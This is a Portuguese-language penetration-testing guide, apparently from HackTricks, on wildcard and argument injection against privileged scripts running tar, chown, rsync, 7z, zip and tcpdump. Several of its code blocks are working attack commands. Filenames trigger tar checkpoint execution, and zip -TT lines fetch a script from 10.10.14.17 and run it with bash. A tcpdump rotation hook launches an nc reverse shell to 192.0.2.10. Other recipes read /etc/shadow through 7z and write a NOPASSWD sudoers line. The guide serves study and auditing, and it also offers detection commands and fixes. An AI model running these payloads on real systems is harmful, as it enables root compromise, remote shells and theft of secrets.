# <span class="translation-source-anchor" id="wildcards-spare-tricks"></span>Truques de curingas que poupam trabalho

{{#include ../../banners/hacktricks-training.md}}

> A injeção de argumentos por curingas (também chamada de *glob*) **ocorre** quando um script privilegiado executa um binário Unix como `tar`, `chown`, `rsync`, `zip`, `7z`, … com um curinga sem aspas, como `*`.  
> Como o shell expande o curinga **antes** de executar o binário, um invasor que pode criar arquivos no diretório de trabalho pode criar nomes de arquivo iniciados por `-` para que sejam interpretados como **opções em vez de dados**, inserindo, na prática, sinalizadores arbitrários ou até comandos.<sup>[[6]](#references)</sup>
> Esta página reúne primitivas úteis e pesquisas recentes até 2026.

Para descobrir tarefas privilegiadas, consulte [cron e temporizadores do systemd](../processes-crontab-systemd-dbus/cron-and-systemd-timers.md). Para saber mais sobre a exposição do rsync específica de daemons, consulte [testes de invasão do rsync](../../network-services-pentesting/873-pentesting-rsync.md).

## <span class="translation-source-anchor" id="chown--chmod"></span>alterar o proprietário / alterar as permissões

Você pode **copiar o proprietário/grupo ou os bits de permissão de um arquivo de referência** abusando da opção `--reference` quando um curinga expande um nome de arquivo com aparência de opção.<sup>[[6]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
# attacker-controlled directory
touch -- .drf.php
chmod 777 -- .drf.php
touch -- "--reference=.drf.php"   # ← filename becomes an argument
```

Quando o root executar posteriormente algo como:

```bash
chown -R alice:alice *.php
chmod -R 644 *.php
```

A opção expandida `--reference=.drf.php` substitui o proprietário/modo explícito, fazendo com que os arquivos correspondentes herdem os metadados de `.drf.php` (e, com a configuração acima, tornando-os graváveis pelo invasor).<sup>[[6]](#references)</sup>

Revise todo o auxiliar privilegiado, não apenas a linha `chown`. Uma alteração de propriedade pode remover os bits set-user-ID ou set-group-ID; [o POSIX deixa o caso privilegiado definido pela implementação](https://pubs.opengroup.org/onlinepubs/9699919799.2013edition/functions/chown.html). Um `chmod` posterior no mesmo trabalho pode restaurar esses bits nos arquivos selecionados anteriormente, alterando o resultado. Confirme a ordem real dos comandos, o diretório gravável do glob, o arquivo afetado e o comportamento dos links, o proprietário e o modo resultantes, e se o sistema de arquivos respeita set-user-ID antes de considerar isso um caminho para obter privilégios de execução. Se o auxiliar não puder ser lido, essas etapas permanecem desconhecidas.

*PoC e ferramenta*: [`wildpwn`](https://github.com/localh0t/wildpwn) (ataque combinado).<sup>[[7]](#references)</sup>
Consulte também o artigo clássico da DefenseCode para obter detalhes.<sup>[[6]](#references)</sup>

---

## <span class="translation-source-anchor" id="gnu-cp-in-a-privileged-script"></span>GNU `cp` em um script privilegiado

Revise um script executado como root que copia do diretório de trabalho escolhido pelo chamador usando um glob sem prefixo, como `cp .version * /etc/app/staged/`, quando um usuário com menos privilégios pode criar nomes de arquivo nesse diretório. O GNU `cp` pode interpretar como opção um nome de arquivo iniciado por hífen que tenha sido expandido a partir de `*`. A opção `--preserve=mode` pode manter os bits de modo da origem em uma nova cópia, e `--target-directory` pode alterar o destino da cópia. Para confirmar qualquer um desses efeitos, é necessário verificar a ramificação exata do script, o estado do destino, os privilégios efetivos, a política do sistema de arquivos e o comportamento do GNU `cp`; apenas o texto de uma regra sudo ou de um script não comprova a elevação de privilégios. Acrescentar `./` aos operandos ou encerrar a análise de opções com `--` impede essa interpretação de nomes iniciados por hífen no GNU `cp` ([Perguntas frequentes do GNU Coreutils](https://www.gnu.org/software/coreutils/faq/coreutils-faq.html), [Manual do `cp`](https://www.gnu.org/software/coreutils/manual/html_node/cp-invocation.html)).

---

## tar

### GNU tar

Execute comandos arbitrários abusando do recurso de **pontos de verificação** do GNU tar e das ações correspondentes.<sup>[[10]](#references)</sup>

```bash
# attacker-controlled directory
echo 'echo pwned > /tmp/pwn' > shell.sh
chmod +x shell.sh
touch -- "--checkpoint=1"
touch -- "--checkpoint-action=exec=sh shell.sh"
```

Quando o root executar, por exemplo, `tar -czf /root/backup.tgz *`, `shell.sh` será executado como root.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="bsdtar--macos-compressor-override-caveat"></span>Ressalva sobre o uso de bsdtar / substituição do compressor no macOS

O `tar` padrão nas versões recentes do macOS (baseado em `libarchive`) *não* oferece a interface `--checkpoint` do GNU tar, mas a documentação do bsdtar indica **--use-compress-program** para selecionar um compressor externo.<sup>[[11]](#references)</sup>

```bash
# macOS example
touch -- "--use-compress-program=sh"
```
Quando um script privilegiado executa `tar -cf backup.tar *`, isso seleciona `sh` por meio do `PATH` da vítima, e o bsdtar o inicia como compressor.<sup>[[11]](#references)</sup> Isso comprova a injeção de opções, mas não é, por si só, um mecanismo confiável para executar comandos arbitrários: um nome de arquivo criado pelo curinga não pode conter `/`, e o bsdtar fornece dados do arquivo compactado, não um comando de shell escolhido pelo atacante. A execução de código também exige um executável controlável, resolvido por meio de `PATH`, ou outro canal de argumentos capaz de especificar um programa útil.

---

## rsync

O `rsync` permite substituir o shell remoto ou o binário remoto por meio de opções de linha de comando, como `-e` e `--rsync-path`.<sup>[[12]](#references)</sup>

```bash
# attacker-controlled directory
touch -- "-e sh shell.sh"        # -e <cmd> => use <cmd> instead of ssh
```

Se o root arquivar posteriormente o diretório com `rsync -az * backup:/srv/`, a opção injetada poderá executar um shell pelo mecanismo de shell remoto.<sup>[[7]](#references)[[12]](#references)</sup>

*PoC*: [`wildpwn`](https://github.com/localh0t/wildpwn) (modo `rsync`).

---

## 7-Zip / 7z / 7za

Mesmo quando o script privilegiado, *por precaução* , prefixa o curinga com `--` (para interromper a análise de opções), a interface de linha de comando do 7-Zip aceita **arquivos de lista** quando o nome do arquivo é precedido por `@`. Combinando isso com um link simbólico, é possível *exfiltrar arquivos arbitrários*.<sup>[[13]](#references)</sup>

```bash
# directory writable by low-priv user
cd /path/controlled
ln -s /etc/shadow   root.txt      # file we want to read
touch @root.txt                  # tells 7z to use root.txt as file list
```

Se o root executar algo como:

```bash
7za a /backup/`date +%F`.7z -t7z -snl -- *
```

O 7-Zip tentará ler `root.txt` (→ `/etc/shadow`) como arquivo de lista e abortará, **imprimindo o conteúdo em stderr**.<sup>[[13]](#references)</sup>

Isso funciona mesmo com `-- *`, pois a interface de linha de comando do 7-Zip aceita explicitamente tanto nomes de arquivos comuns quanto `@listfiles` como argumentos posicionais; assim, um nome de arquivo literal como `@root.txt` continua sendo tratado de forma especial.<sup>[[13]](#references)</sup>

---

## zip

### <span class="translation-source-anchor" id="archive-name-injection-in-info-zip-zip--t"></span>Injeção por nome de arquivo no Info-ZIP `zip -T`

Existe um vetor de ataque separado quando um wrapper privilegiado **testa um arquivo compactado com nome escolhido pelo atacante** com `zip -T`, mesmo que o wrapper passe esse nome como um único argumento entre aspas e nunca expanda `*`. As versões Unix afetadas do Info-ZIP interpolam o caminho do arquivo compactado no comando usado para invocar o testador. Metacaracteres de shell no **nome do arquivo** do arquivo compactado — não em uma entrada do arquivo nem em uma opção `-TT` injetada — podem então executar com a identidade do wrapper.<sup>[[19]](#references)[[20]](#references)</sup>

Verifique o status dos patches do pacote instalado: a Debian corrigiu isso no `zip` 3.0-16, e as atualizações retroportadas dos fornecedores podem usar uma versão diferente. A versão do `zip` para macOS não foi afetada no relatório original.<sup>[[19]](#references)[[21]](#references)</sup>

Em um diretório de teste descartável, numa versão afetada, esta prova de conceito inofensiva cria um arquivo compactado cujo nome literal contém sintaxe de shell e, em seguida, pede ao `zip -T` que o teste. O arquivo marcador demonstra que o comando do testador foi interpretado por um shell; isso **não** exige controlar o conteúdo do arquivo compactado além de criar um arquivo válido.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
printf 'test\n' > input.txt
zip "';id >marker;'.zip" input.txt
zip -T "';id >marker;'.zip"
cat marker
```

### <span class="translation-source-anchor" id="option-looking-member-filenames"></span>Nomes de arquivo de membros que parecem opções

Há duas outras primitivas práticas quando um aplicativo passa nomes de arquivo controlados pelo usuário para `zip` (seja por meio de um curinga ou enumerando nomes sem `--`). Elas exigem o controle dos argumentos passados como *membros* , e não do caminho do arquivo do arquivo compactado.<sup>[[2]](#references)[[3]](#references)</sup>

- RCE por meio de um gancho de teste: `-T` ativa a opção “testar arquivo compactado” e `-TT <cmd>` substitui o programa de teste por um programa arbitrário (forma longa: `--unzip-command <cmd>`). Se for possível injetar nomes de arquivos que comecem com `-`, divida as opções entre nomes distintos para que a análise das opções curtas funcione.<sup>[[2]](#references)[[3]](#references)</sup>

```bash
# Attacker-controlled filenames (e.g., in an upload directory)
# 1) A file literally named: -T
# 2) A file named: -TT wget 10.10.14.17 -O s.sh; bash s.sh; echo x
# 3) Any benign file to include (e.g., data.pcap)
# When the privileged code runs: zip out.zip <files...>
# zip will execute: wget 10.10.14.17 -O s.sh; bash s.sh; echo x
```

Observações
- NÃO tente usar um único nome de arquivo como `'-T -TT <cmd>'` — as opções curtas são analisadas caractere por caractere, e isso falhará. Use argumentos separados, como mostrado.<sup>[[3]](#references)</sup>
- Se o aplicativo remover as barras dos nomes de arquivos, baixe de um host/IP sem caminho (caminho padrão `/index.html`) e salve localmente com `-O`; em seguida, execute.<sup>[[3]](#references)</sup>
- É possível depurar a análise com `-sc` (exibir os argumentos processados) ou `-h2` (mais ajuda) para entender como os argumentos são interpretados.<sup>[[3]](#references)</sup>

Exemplo (comportamento local no zip 3.0).<sup>[[3]](#references)</sup>

```bash
zip test.zip -T '-TT wget 10.10.14.17/shell.sh' test.pcap    # fails to parse
zip test.zip -T '-TT wget 10.10.14.17 -O s.sh; bash s.sh' test.pcap  # runs wget + bash
```

- Exfiltração/vazamento de dados: se a camada web reproduzir stdout/stderr do `zip` (algo comum em wrappers ingênuos), opções injetadas como `--help` ou erros causados por opções inválidas aparecerão na resposta HTTP, confirmando a injeção na linha de comando e ajudando a ajustar o payload.<sup>[[3]](#references)</sup>

---

## <span class="translation-source-anchor" id="additional-option-injection-candidates"></span>Outros candidatos a injeção de opções

Quando um wrapper privilegiado expande um diretório gravável usando um curinga, vale a pena verificar estas opções documentadas.<sup>[[15]](#references)[[16]](#references)[[17]](#references)</sup>

| Binário | Opção a explorar | Efeito |
| --- | --- | --- |
| `flock` | `-c <cmd>` | Passar uma cadeia de comando para um shell |
| `git`   | `-c core.sshCommand=<cmd>` | Usar `<cmd>` em vez de SSH para buscar/enviar dados do Git |
| `scp`   | `-S <program>` | Usar um programa de conexão compatível com SSH alternativo |

Essas primitivas são verificações úteis além dos clássicos *tar/rsync/zip* .

---

## <span class="translation-source-anchor" id="hunting-vulnerable-wrappers-and-jobs"></span>Procurar wrappers e tarefas vulneráveis

Estudos de caso recentes e orientações de detecção mostram que a injeção de curingas/argv já não é apenas um problema de **cron + tar** .<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup> A mesma classe de falha continua aparecendo em:

- recursos da Web que "baixam tudo como zip/tar" de diretórios de uploads controlados por invasores
- shells de depuração de fornecedores/dispositivos que expõem um wrapper de **tcpdump** com campos de nome de arquivo/filtro controlados por invasores
- tarefas de backup ou rotação que executam `tar`, `rsync`, `7z`, `zip`, `chown` ou `chmod` em diretórios graváveis

Comandos úteis para triagem (a invocação de `pspy` usa as opções documentadas de eventos de processos/arquivos e intervalo).<sup>[[14]](#references)</sup>

```bash
# Hunt for interesting binaries fed with globs or positional user data
rg -n --hidden --follow \
  '(tar|bsdtar|rsync|zip|7z|7za|chown|chmod|tcpdump).*(\*|\$@|\$\*)' \
  /etc /opt /usr/local /srv 2>/dev/null

# Watch real argv during cron/systemd execution
pspy64 -pf -i 1000 | rg 'tar|rsync|zip|7z|tcpdump|chown|chmod'

# Sudoers rules that constrain one argument but still allow extra flags
sudo -l
rg -n 'tcpdump|zip|tar|rsync' /etc/sudoers /etc/sudoers.d 2>/dev/null
```

Heurísticas rápidas:

- `-- *` é uma boa correção para muitas ferramentas GNU, mas **não** para `7z`/`7za`, pois `@listfiles` são analisados separadamente.<sup>[[13]](#references)</sup>
- Para `zip`, procure wrappers que enumerem diretamente nomes de arquivos controlados pelo usuário; a separação de opções curtas (`-T` + `-TT <cmd>`) ainda funciona mesmo sem um curinga do shell.<sup>[[2]](#references)[[3]](#references)</sup>
- Para `tcpdump`, preste atenção especial aos wrappers que permitem controlar os **nomes dos arquivos de saída**, as **configurações de rotação** ou os argumentos de **reprodução de arquivos de captura** .<sup>[[18]](#references)</sup>

---

## <span class="translation-source-anchor" id="tcpdump-rotation-hooks--g-w-z-rce-via-argv-injection-in-wrappers"></span>Ganchos de rotação do tcpdump (-G/-W/-z): RCE por injeção de argv em wrappers

Quando um shell restrito ou wrapper de fornecedor monta uma linha de comando `tcpdump` concatenando campos controlados pelo usuário (por exemplo, um parâmetro de "nome de arquivo") sem aspas/validação rigorosas, é possível inserir sinalizadores extras de `tcpdump`. A combinação de `-G` (rotação baseada em tempo), `-W` (limite do número de arquivos) e `-z <cmd>` (comando pós-rotação) permite a execução de comandos arbitrários como o usuário que executa o tcpdump (geralmente root em dispositivos).<sup>[[1]](#references)[[4]](#references)[[18]](#references)</sup>

Preconditions:

- Você pode influenciar o `argv` passado ao `tcpdump` (por exemplo, por meio de um wrapper como `/debug/tcpdump --filter=... --file-name=<HERE>`).<sup>[[4]](#references)[[18]](#references)</sup>
- O wrapper não sanitiza espaços nem tokens prefixados com `-` no campo de nome do arquivo.<sup>[[4]](#references)</sup>

PoC clássico (executa um script de shell reverso a partir de um caminho gravável).<sup>[[4]](#references)[[18]](#references)</sup>

```sh
# Reverse shell payload saved on the device (e.g., USB, tmpfs)
cat > /mnt/disk1_1/rce.sh <<'EOF'
#!/bin/sh
rm -f /tmp/f; mknod /tmp/f p; cat /tmp/f|/bin/sh -i 2>&1|nc 192.0.2.10 4444 >/tmp/f
EOF
chmod +x /mnt/disk1_1/rce.sh

# Inject additional tcpdump flags via the unsafe "file name" field
/debug/tcpdump --filter="udp port 1234" \
  --file-name="test -i any -W 1 -G 1 -z /mnt/disk1_1/rce.sh"

# On the attacker host
nc -6 -lvnp 4444 &
# Then send any packet that matches the BPF to force a rotation
printf x | nc -u -6 [victim_ipv6] 1234
```

Details:

- `-G 1` faz a rotação a cada segundo, e `-W 1` para após um arquivo rotacionado; a captura precisa receber um pacote correspondente antes da rotação.<sup>[[18]](#references)</sup>
- `-z <cmd>` executa o comando pós-rotação uma vez por rotação e passa o caminho do arquivo de captura fechado como argumento; certifique-se de que o tratamento dos argumentos do script/interpretador corresponda ao seu payload.<sup>[[18]](#references)</sup>

Variantes sem mídia removível:

- Se você tiver qualquer outro recurso primitivo para gravar arquivos (por exemplo, um wrapper de comando separado que permita redirecionar a saída), coloque seu script em um caminho conhecido e acione `-z /path/script.sh`; se necessário, faça o script chamar o próprio `/bin/sh`.<sup>[[18]](#references)</sup>
- Se um wrapper do fornecedor permitir escolher o caminho de rotação, audite esse controle de caminho apenas em conjunto com um comando pós-rotação que interprete seu argumento de arquivo de captura; controlar o caminho, por si só, não executa o conteúdo do arquivo.<sup>[[18]](#references)</sup>

---

## <span class="translation-source-anchor" id="sudoers-tcpdump-with-wildcardsadditional-args--arbitrary-writeread-and-root"></span>sudoers: tcpdump com curingas/argumentos adicionais → gravação/leitura arbitrária e root

Exemplo de antipadrão no sudoers:<sup>[[3]](#references)</sup>

```text
(ALL : ALL) NOPASSWD: /usr/bin/tcpdump -c10 -w/var/cache/captures/*/<GUID-PATTERN> -F/var/cache/captures/filter.<GUID-PATTERN>
```

A regra deixa várias opções disponíveis conforme o analisador documentado do tcpdump:<sup>[[3]](#references)[[18]](#references)</sup>
- O curinga `*` e os padrões permissivos restringem apenas o primeiro argumento `-w`. `tcpdump` aceita várias opções `-w`; a última prevalece.<sup>[[3]](#references)[[18]](#references)</sup>
- A regra não fixa outras opções, portanto `-Z`, `-r`, `-V` etc. são permitidas.<sup>[[3]](#references)[[18]](#references)</sup>

Os recursos primitivos relevantes estão documentados abaixo.<sup>[[3]](#references)[[18]](#references)</sup>
- Substitua o caminho de destino com um segundo `-w` (o primeiro apenas satisfaz o sudoers).<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ \
  -w /dev/shm/out.pcap \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- Use travessia de diretórios no primeiro `-w` para sair da árvore restrita.<sup>[[3]](#references)</sup>

```bash
sudo tcpdump -c10 \
  -w/var/cache/captures/a/../../../../dev/shm/out \
  -F/var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- Force a propriedade dos arquivos de saída com `-Z root` (cria arquivos pertencentes ao root em qualquer lugar).<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ -Z root \
  -w /dev/shm/root-owned \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- Gravação estruturada em PCAP, reproduzindo uma captura preparada com `-r`. A saída de `-w` inclui cabeçalhos binários de PCAP, portanto **não** permite gravação arbitrária de bytes exatos em geral. Um consumidor de texto, como o sudoers, ainda pode aceitar uma linha de payload posterior, mesmo após rejeitar o cabeçalho como sintaxe inválida; verifique o comportamento desse consumidor antes de confiar na gravação.<sup>[[3]](#references)[[18]](#references)</sup>

<details>
<summary>Reproduza um PCAP com uma linha do sudoers incorporada</summary>

```bash
# On attacker box: craft a UDP packet stream that carries the target line
printf '\n\nfritz ALL=(ALL:ALL) NOPASSWD: ALL\n' > sudoers
sudo tcpdump -w sudoers.pcap -c10 -i lo -A udp port 9001 &
cat sudoers | nc -u 127.0.0.1 9001; kill %1

# On victim (sudoers rule allows tcpdump as above)
sudo tcpdump -c10 -w/var/cache/captures/a/ -Z root \
  -r sudoers.pcap -w /etc/sudoers.d/1111-aaaa \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
# The output begins with PCAP bytes; validate the target parser before using it.
```

</details>

- Leitura arbitrária de arquivos/vazamento de segredos com `-V <file>` (interpreta uma lista de arquivos de captura). As mensagens de erro geralmente repetem linhas, expondo o conteúdo.<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ -V /root/root.txt \
  -w /tmp/dummy \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

---



## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [GTFOBins - tcpdump](https://gtfobins.github.io/gtfobins/tcpdump/)
- [2] [GTFOBins - zip](https://gtfobins.github.io/gtfobins/zip/)
- [3] [0xdf - HTB Dump: injeção de argumentos do Zip para RCE + escalação de privilégios por configuração incorreta do sudo para tcpdump](https://0xdf.gitlab.io/2025/11/04/htb-dump.html)
- [4] [FiberGateway GR241AG - Cadeia completa de exploração](https://r0ny.net/FiberGateway-GR241AG-Full-Exploit-Chain/)
- [5] [Elastic - Possível shell detectado por injeção de curinga](https://www.elastic.co/guide/en/security/current/prebuilt-rule-8-19-20-potential-shell-via-wildcard-injection-detected.html)
- [6] [De Volta para o Futuro: curingas Unix à solta (DefenseCode)](https://www.exploit-db.com/papers/33930)
- [7] [wildpwn](https://github.com/localh0t/wildpwn)
- [8] [invocação de `chown` do GNU Coreutils](https://www.gnu.org/software/coreutils/manual/html_node/chown-invocation.html)
- [9] [invocação de `chmod` do GNU Coreutils](https://www.gnu.org/software/coreutils/manual/html_node/chmod-invocation.html)
- [10] [pontos de verificação do GNU tar](https://www.gnu.org/software/tar/manual/html_section/checkpoints.html)
- [11] [manual do bsdtar(1)](https://man.freebsd.org/cgi/man.cgi?query=bsdtar&sektion=1)
- [12] [manual do rsync(1)](https://download.samba.org/pub/rsync/rsync.1)
- [13] [sintaxe da linha de comando do 7-Zip](https://7-zip.opensource.jp/chm/cmdline/syntax.htm)
- [14] [pspy](https://github.com/DominicBreuker/pspy)
- [15] [manual do flock(1)](https://kernel.googlesource.com/pub/scm/utils/util-linux/util-linux/+/refs/tags/v2.41.1/sys-utils/flock.1.adoc)
- [16] [Git configuration documentation](https://git-scm.com/docs/git-config)
- [17] [manual do `scp` do OpenBSD](https://man.openbsd.org/scp)
- [18] [manual do tcpdump(8)](https://man7.org/linux/man-pages/man8/tcpdump.8.html)
- [19] [Harry Sintonen - injeção de comandos na opção test do Info-ZIP](https://sintonen.fi/advisories/infozip-test-option-command-injection.txt)
- [20] [oss-security - divulgação de injeção de comandos na opção test do Info-ZIP](https://www.openwall.com/lists/oss-security/2026/08/14/1)
- [21] [Debian - correção para injeção de comandos no Info-ZIP](https://sources.debian.org/data/main/z/zip/3.0-16/debian/patches/fix-command-injection.patch)
{{#include ../../banners/hacktricks-training.md}}
